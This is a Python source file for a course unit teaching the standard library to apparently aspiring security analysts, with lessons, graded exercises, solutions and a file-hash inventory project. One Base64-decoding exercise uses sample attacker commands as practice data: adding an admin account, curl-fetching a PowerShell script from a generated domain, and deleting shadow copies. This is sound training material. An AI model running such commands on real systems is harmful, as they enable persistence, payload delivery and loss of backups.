"""Unit 10 - The standard library: import, hashlib, datetime, ipaddress, base64, collections.Counter."""
import hashlib

from .course import Ex, Lesson, Unit, q
from . import data as D

# ------------------------------------------------------------------ 10.1 import
L1 = Lesson("10.1", "Modules and import", """
Python comes with a huge **standard library**: modules for hashing, dates, IP addresses, JSON, networking, and more - already installed,
no downloads. You load one with `import`:

```python run
import math
print(math.ceil(7 / 2))        # module.name
from math import floor          # or take one name out of it
print(floor(3.9))
import statistics as st         # or give it a short nickname
print(st.mean([3, 7, 8]))
```

| Module | For |
|---|---|
| `pathlib`, `os` | files and folders |
| `hashlib` | MD5, SHA-1, SHA-256 hashes |
| `datetime` | dates, times, differences between them |
| `ipaddress` | IPs and networks (is it private? is it in this subnet?) |
| `base64` | encoding/decoding Base64 |
| `collections` | `Counter` for counting, and more |
| `re` | regular expressions (Unit 11) |
| `csv`, `json` | data formats (Unit 12) |
| `socket` | networking (Unit 13) |

Put imports at the **top** of your script. Before writing something yourself, check whether the standard library already does it - it's
tested, fast, and handles the edge cases you'd miss.
""", [
    Ex("10.1a", "write", "Round up the batches", "A scanner checks hosts in batches of `size`. Print how many batches are needed for `hosts` hosts. Use `math.ceil`.",
       make=lambda r: {"h": r.randrange(10, 500), "s": r.choice([8, 16, 25, 32, 50])}, given=lambda v: f"hosts = {v['h']}\nsize = {v['s']}",
       solution="import math\n\nprint(math.ceil(hosts / size))", hints=["import math at the top.", "math.ceil() rounds UP to a whole number."]),
    Ex("10.1b", "write", "Median response time", "Print the median of `times` using the `statistics` module.",
       make=lambda r: {"t": [r.randrange(20, 900) for _ in range(r.randrange(3, 9))]}, given=lambda v: f"times = {q(v['t'])}",
       solution="import statistics\n\nprint(statistics.median(times))", hints=["import statistics", "statistics.median(times)"]),
], key=["import module / from module import name / import module as nick", "The standard library is already installed", "Imports go at the top"])

# ------------------------------------------------------------------ 10.2 hashlib
L2 = Lesson("10.2", "Hashing with hashlib", """
A **hash** is a fixed-length fingerprint of data. Change one byte and the hash changes completely. Analysts use hashes to identify malware
(look it up on a threat-intel site), to prove evidence wasn't altered, and to spot known-bad files.

```python run
import hashlib

text = "invoice.exe"
print(hashlib.sha256(text.encode()).hexdigest())
print(hashlib.md5(text.encode()).hexdigest())
```

Hash functions work on **bytes**, not text: `.encode()` turns a string into bytes (UTF-8). `.hexdigest()` gives the familiar hex string.

To hash a **file**, open it in binary mode (`"rb"`) and hash its bytes:

```python
with open("sample.bin", "rb") as f:
    print(hashlib.sha256(f.read()).hexdigest())
```

(For huge files, read and `.update()` the hash in chunks - same result, less memory.)

MD5 and SHA-1 are broken for security purposes (collisions can be made on purpose), but still common in threat feeds; SHA-256 is the standard.
""", [
    Ex("10.2a", "write", "SHA-256 of a string", "Print the SHA-256 hex digest of `text`.",
       make=lambda r: {"t": r.choice(["update.exe", "payload", D.user(r) + "@" + D.domain(r), "hunter2", D.url(r)])}, given=lambda v: f"text = {q(v['t'])}",
       solution="import hashlib\n\nprint(hashlib.sha256(text.encode()).hexdigest())", hints=["Hashes need bytes: text.encode().", "hashlib.sha256(...).hexdigest()"]),
    Ex("10.2b", "write", "Hash a file", "Print the MD5 hex digest of the file `sample.bin` (read it in binary mode).",
       make=lambda r: {"c": "".join(r.choice("abcdefghij0123456789") for _ in range(r.randrange(20, 200)))}, files=lambda v: {"sample.bin": v["c"]},
       solution='import hashlib\n\nwith open("sample.bin", "rb") as f:\n    print(hashlib.md5(f.read()).hexdigest())', hints=['Open with "rb" to get bytes.', "hashlib.md5(f.read()).hexdigest()"]),
    Ex("10.2c", "write", "Known bad?", "`bad_hashes` is a set of SHA-256 hashes from a threat feed. Hash each file named in `files` and print `<name> BAD` or `<name> ok`.",
       make=lambda r: (lambda fs: {"fs": fs, "bad": [hashlib.sha256(fs[n].encode()).hexdigest() for n in r.sample(sorted(fs), 1)] + [D.sha256(r)]})(
           {n: "MZ" + "".join(r.choice("abcdef0123") for _ in range(r.randrange(30, 90))) for n in r.sample(["a.exe", "b.dll", "c.ps1", "d.js"], 3)}),
       given=lambda v: f"files = {q(sorted(v['fs']))}\nbad_hashes = set({q(v['bad'])})", files=lambda v: v["fs"],
       solution='import hashlib\n\nfor name in files:\n    with open(name, "rb") as f:\n        h = hashlib.sha256(f.read()).hexdigest()\n    if h in bad_hashes:\n        print(name, "BAD")\n    else:\n        print(name, "ok")',
       hints=['Hash each file\'s bytes ("rb").', "Check the hex digest with in bad_hashes."]),
    Ex("10.2d", "mcq", "Why .encode()?", 'Why does `hashlib.sha256("abc")` fail, while `hashlib.sha256("abc".encode())` works?',
       options=["Hash functions take bytes, not text", "The string is too short", "sha256 needs a file name", "Strings must be uppercase"], answer=0,
       why="Hashes work on raw bytes. .encode() converts the text to bytes (UTF-8 by default); files opened with \"rb\" already give bytes."),
], key=["hashlib.sha256(data_bytes).hexdigest()", "text.encode() makes bytes; open(name, \"rb\") reads bytes", "SHA-256 for security; MD5/SHA-1 still appear in feeds"])

# ------------------------------------------------------------------ 10.3 datetime
L3 = Lesson("10.3", "Dates and times with datetime", """
Logs are all about **when**. `datetime` turns timestamp text into objects you can compare and subtract:

```python run
from datetime import datetime, timedelta

a = datetime.strptime("2026-03-14 02:11:09", "%Y-%m-%d %H:%M:%S")
b = datetime.strptime("2026-03-14 02:15:39", "%Y-%m-%d %H:%M:%S")
gap = b - a                       # a timedelta
print(gap, gap.total_seconds())
print(a.hour, a.strftime("%d %b %Y"))
print(a + timedelta(hours=1))
```

`strptime` = string **p**arse time (text → datetime); `strftime` = string **f**ormat time (datetime → text). The format codes:

| Code | Means | Example |
|---|---|---|
| `%Y` `%m` `%d` | year, month, day | 2026 03 14 |
| `%H` `%M` `%S` | hour (24h), minute, second | 02 11 09 |
| `%b` | short month name | Mar |
| `%a` | short weekday | Sat |

Comparing datetimes (`a < b`) and sorting them works as you'd expect - unlike sorting raw strings in other formats.
""", [
    Ex("10.3a", "write", "Seconds between events", "`first` and `last` are timestamps like `2026-03-14 02:11:09`. Print how many seconds apart they are, as a whole number.",
       make=lambda r: (lambda d, h: {"a": f"{d} {h:02d}:{r.randrange(60):02d}:{r.randrange(60):02d}", "b": f"{d} {h + r.randrange(0, 3):02d}:{r.randrange(60):02d}:{r.randrange(60):02d}"})(D.date_str(r), r.randrange(0, 20)),
       given=lambda v: f"first = {q(min(v['a'], v['b']))}\nlast = {q(max(v['a'], v['b']))}",
       solution='from datetime import datetime\n\nfmt = "%Y-%m-%d %H:%M:%S"\ngap = datetime.strptime(last, fmt) - datetime.strptime(first, fmt)\nprint(int(gap.total_seconds()))',
       hints=['Parse both with datetime.strptime(text, "%Y-%m-%d %H:%M:%S").', "Subtract them, then int(gap.total_seconds())."]),
    Ex("10.3b", "write", "Logins after hours", "`stamps` is a list of login timestamps. Print the ones whose hour is before 7 or 20 and later, one per line.",
       make=lambda r: {"s": [f"{D.date_str(r)} {D.time_str(r)}" for _ in range(r.randrange(4, 9))]}, given=lambda v: f"stamps = {q(v['s'])}",
       solution='from datetime import datetime\n\nfor s in stamps:\n    t = datetime.strptime(s, "%Y-%m-%d %H:%M:%S")\n    if t.hour < 7 or t.hour >= 20:\n        print(s)',
       hints=["Parse each one, then check t.hour.", "if t.hour < 7 or t.hour >= 20:"], cases=[{"s": ["2026-01-01 06:59:59", "2026-01-01 07:00:00", "2026-01-01 20:00:00"]}]),
    Ex("10.3c", "write", "Reformat for the report", "`stamp` is like `2026-03-14 02:11:09`. Print it as `14 Mar 2026, 02:11`.",
       make=lambda r: {"s": f"{D.date_str(r)} {D.time_str(r)}"}, given=lambda v: f"stamp = {q(v['s'])}",
       solution='from datetime import datetime\n\nt = datetime.strptime(stamp, "%Y-%m-%d %H:%M:%S")\nprint(t.strftime("%d %b %Y, %H:%M"))', hints=["Parse with strptime, format with strftime.", '"%d %b %Y, %H:%M"']),
    Ex("10.3d", "write", "Burst detector", "`stamps` is a sorted list of failed-login timestamps. Print `BURST` if any two **consecutive** ones are 10 seconds apart or less, otherwise `calm`.",
       make=lambda r: (lambda base: {"s": [f"2026-05-01 {base:02d}:{m:02d}:{sec:02d}" for m, sec in sorted((r.randrange(60), r.randrange(60)) for _ in range(r.randrange(3, 7)))]})(r.randrange(24)),
       given=lambda v: f"stamps = {q(v['s'])}",
       solution='from datetime import datetime\n\ntimes = [datetime.strptime(s, "%Y-%m-%d %H:%M:%S") for s in stamps]\nburst = False\nfor i in range(1, len(times)):\n    if (times[i] - times[i - 1]).total_seconds() <= 10:\n        burst = True\nprint("BURST" if burst else "calm")',
       hints=["Parse them all into a list first.", "Compare each one with the one before it: times[i] - times[i - 1].", '"BURST" if burst else "calm" picks one of two values.'],
       cases=[{"s": ["2026-05-01 01:00:00", "2026-05-01 01:00:10"]}, {"s": ["2026-05-01 01:00:00", "2026-05-01 01:00:11"]}]),
], key=["datetime.strptime(text, fmt) parses; .strftime(fmt) formats", "%Y-%m-%d %H:%M:%S", "b - a gives a timedelta; .total_seconds()", "x if cond else y picks a value"])

# ------------------------------------------------------------------ 10.4 ipaddress
L4 = Lesson("10.4", "IP addresses with ipaddress", """
Remember the IP validator you built in Unit 7? The `ipaddress` module does it properly - including IPv6 and every special range:

```python run
import ipaddress

ip = ipaddress.ip_address("10.4.20.7")
print(ip.is_private, ip.is_global, ip.version)

net = ipaddress.ip_network("10.4.0.0/16")
print(ip in net)
print(net.num_addresses)

try:
    ipaddress.ip_address("300.1.1.1")
except ValueError:
    print("not an IP")
```

That last part is how you **validate** an IP: `ip_address()` raises `ValueError` for anything that isn't one.

Checking "is this IP inside our subnets?" is a daily task: allowlists, VPN pools, cloud ranges, scoping a scan.
""", [
    Ex("10.4a", "write", "Private or public", "For each address in `ips`, print `<ip> private`, `<ip> public`, or `<ip> invalid`. Use `ipaddress`.",
       make=lambda r: {"i": [r.choice([D.private_ip(r), D.public_ip(r), "999.1.1.1", "localhost", D.public_ip(r)]) for _ in range(r.randrange(3, 7))]}, given=lambda v: f"ips = {q(v['i'])}",
       solution='import ipaddress\n\nfor s in ips:\n    try:\n        ip = ipaddress.ip_address(s)\n    except ValueError:\n        print(s, "invalid")\n        continue\n    print(s, "private" if ip.is_private else "public")',
       hints=["ipaddress.ip_address(s) raises ValueError for bad input.", "ip.is_private is True or False."], cases=[{"i": ["10.0.0.1", "8.8.8.8", "x"]}]),
    Ex("10.4b", "write", "Inside our network?", "`office` is a network like `10.20.0.0/16`. Print each IP in `logins` that is **outside** it.",
       make=lambda r: (lambda a: {"n": f"10.{a}.0.0/16", "l": [r.choice([f"10.{a}.{r.randrange(256)}.{r.randrange(1, 255)}", D.public_ip(r), D.private_ip(r)]) for _ in range(r.randrange(4, 8))]})(r.randrange(256)),
       given=lambda v: f"office = {q(v['n'])}\nlogins = {q(v['l'])}",
       solution='import ipaddress\n\nnet = ipaddress.ip_network(office)\nfor s in logins:\n    if ipaddress.ip_address(s) not in net:\n        print(s)',
       hints=["ipaddress.ip_network(office) makes the network.", "ip_address(s) not in net"]),
    Ex("10.4c", "write", "How big is the subnet?", "Print how many addresses are in the network `cidr`.",
       make=lambda r: {"c": f"10.{r.randrange(256)}.{r.randrange(256)}.0/{r.choice([22, 24, 26, 28, 30])}"}, given=lambda v: f"cidr = {q(v['c'])}",
       solution="import ipaddress\n\nprint(ipaddress.ip_network(cidr).num_addresses)", hints=["ip_network(cidr).num_addresses"]),
], key=["ipaddress.ip_address(s) - ValueError if invalid", ".is_private / .is_global", "ip in ipaddress.ip_network(\"10.0.0.0/8\")"])

# ------------------------------------------------------------------ 10.5 base64 and Counter
L5 = Lesson("10.5", "base64 and collections.Counter", """
**Base64** turns bytes into plain letters and digits so they survive email, URLs and command lines. Attackers love it for hiding
payloads - e.g. PowerShell's `-EncodedCommand`. Decoding it is everyday analyst work:

```python run
import base64

blob = base64.b64encode("whoami /all".encode()).decode()
print(blob)
print(base64.b64decode(blob).decode())
```

(PowerShell's encoded commands are UTF-16LE: decode them with `.decode("utf-16-le")` instead.)

**Counter** does the counting-with-a-dict pattern for you, and ranks too:

```python run
from collections import Counter

ips = ["8.8.8.8", "1.1.1.1", "8.8.8.8", "9.9.9.9", "8.8.8.8", "1.1.1.1"]
c = Counter(ips)
print(c["8.8.8.8"])
print(c.most_common(2))
```

`most_common()` sorts by count (ties stay in first-seen order).
""", [
    Ex("10.5a", "write", "Decode the payload", "`blob` is Base64-encoded text from a suspicious command line. Print the decoded text.",
       make=lambda r: {"b": __import__("base64").b64encode(r.choice(["whoami /all", "net user admin P@ss /add", f"curl http://{D.domain(r, True)}/a.ps1", "vssadmin delete shadows /all"]).encode()).decode()},
       given=lambda v: f"blob = {q(v['b'])}", solution="import base64\n\nprint(base64.b64decode(blob).decode())", hints=["base64.b64decode(blob) gives bytes.", ".decode() turns bytes back into text."]),
    Ex("10.5b", "write", "Encode it", "Print `cmd` encoded as Base64 (as text).",
       make=lambda r: {"c": r.choice(["ipconfig /all", "Get-Process", f"ping {D.public_ip(r)}", "systeminfo"])}, given=lambda v: f"cmd = {q(v['c'])}",
       solution="import base64\n\nprint(base64.b64encode(cmd.encode()).decode())", hints=["Encode the text to bytes first, then b64encode.", ".decode() at the end makes it text."]),
    Ex("10.5c", "write", "Top 3 with Counter", "`users` lists the user of every failed login. Print the 3 most common as `<user> <count>`, one per line.",
       make=lambda r: (lambda us: {"u": [r.choices(us, weights=[8, 5, 3, 2, 1])[0] for _ in range(r.randrange(8, 20))]})(D.users(r, 5)), given=lambda v: f"users = {q(v['u'])}",
       solution="from collections import Counter\n\nfor user, n in Counter(users).most_common(3):\n    print(user, n)", hints=["Counter(users) counts them all.", ".most_common(3) gives the top 3 (user, count) pairs."]),
], key=["base64.b64decode(blob).decode() / base64.b64encode(text.encode()).decode()", "PowerShell -EncodedCommand is UTF-16LE", "Counter(items).most_common(n)"])

# ------------------------------------------------------------------ Unit 10 project
def _p10_make(r):
    names = r.sample(["tools/psexec.exe", "tools/nmap.exe", "docs/report.pdf", "temp/update.exe", "temp/run.ps1", "home/notes.txt", "home/pic.png"], 5)
    files = {n: ("MZ" if n.endswith(".exe") else "") + "".join(r.choice("abcdefghijklmnop0123456789") for _ in range(r.randrange(40, 200))) for n in names}
    bad = [hashlib.sha256(files[n].encode()).hexdigest() for n in r.sample(names, 2)] + [D.sha256(r)]
    return {"files": files, "bad": bad}


P10 = Ex("p10", "write", "Project: File hash inventory", """
Incident response wants a fingerprint of every file in the `evidence` folder, checked against a threat-intel feed.

The file `known_bad.txt` (next to your script, not in `evidence`) lists one SHA-256 hash per line.

For every file anywhere under `evidence` (use `rglob("*")` and keep only files), in **sorted** order by path, print:

```
evidence/temp/update.exe  2c26b46b68ff  412 bytes  BAD
```

- the path with forward slashes, left-aligned in 28 characters
- the first 12 characters of its SHA-256, then two spaces
- its size in bytes, then two spaces
- `BAD` if its hash is in `known_bad.txt`, otherwise `ok`

Then print `Files: N, bad: M`.
""", make=_p10_make, files=lambda v: dict({f"evidence/{n}": t for n, t in v["files"].items()}, **{"known_bad.txt": "\n".join(v["bad"]) + "\n"}),
       solution='import hashlib\nfrom pathlib import Path\n\nwith open("known_bad.txt", encoding="utf-8") as f:\n    bad = set(line.strip() for line in f if line.strip())\n'
                'total = 0\nflagged = 0\nfor p in sorted(Path("evidence").rglob("*")):\n    if not p.is_file():\n        continue\n    data = p.read_bytes()\n'
                '    h = hashlib.sha256(data).hexdigest()\n    verdict = "BAD" if h in bad else "ok"\n    total += 1\n    if verdict == "BAD":\n        flagged += 1\n'
                '    print(f"{p.as_posix():<28}{h[:12]}  {len(data)} bytes  {verdict}")\nprint(f"Files: {total}, bad: {flagged}")',
       steps=["Load the known-bad hashes into a set (strip each line)", "Walk evidence with rglob(\"*\"), sorted, skipping folders", "Hash each file's bytes (p.read_bytes())",
              "Print each line with an f-string: {path:<28}", "Count files and bad ones; print the summary"],
       hints=["p.read_bytes() gives a file's bytes in one call.", "p.is_file() skips the folders rglob also finds.", 'f"{p.as_posix():<28}{h[:12]}  {len(data)} bytes  {verdict}"'],
       project=True)

UNIT = Unit(10, "The standard library", "Use what Python already ships with: hashes, dates, IP networks, Base64 and Counter.", [L1, L2, L3, L4, L5], P10)
